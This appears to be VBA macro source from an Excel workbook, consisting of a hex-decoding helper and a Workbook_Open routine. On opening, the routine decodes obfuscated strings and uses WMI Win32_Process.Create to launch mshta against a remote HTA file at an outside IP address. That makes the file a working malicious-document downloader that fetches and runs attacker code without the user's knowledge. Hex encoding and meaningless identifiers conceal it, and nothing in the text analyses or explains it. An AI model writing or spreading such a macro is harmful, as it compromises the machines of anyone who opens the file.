Attribute VB_Name = "Module1"
Sub Workbook_Open()
Dim pid
GetObject(aswwpyqkkiqkogh("77696e6d") & aswwpyqkkiqkogh("676d74733a5c5c2e5c726f6f745c63696d76323a57696e33325f50726f63657373")).Create aswwpyqkkiqkogh("6d7368746120687474703a2f2f3139382e") & aswwpyqkkiqkogh("35312e3130302e31322f782e687461"), Null, Null, pid
End Sub

Attribute VB_Name = "Module2"
Function aswwpyqkkiqkogh(ByVal ybfpvswna As String) As String
Dim lhgkyiqhlv As Long
For lhgkyiqhlv = 1 To Len(ybfpvswna) Step 2
aswwpyqkkiqkogh = aswwpyqkkiqkogh & Chr$(Val("&H" & Mid$(ybfpvswna, lhgkyiqhlv, 2)))
Next lhgkyiqhlv
End Function
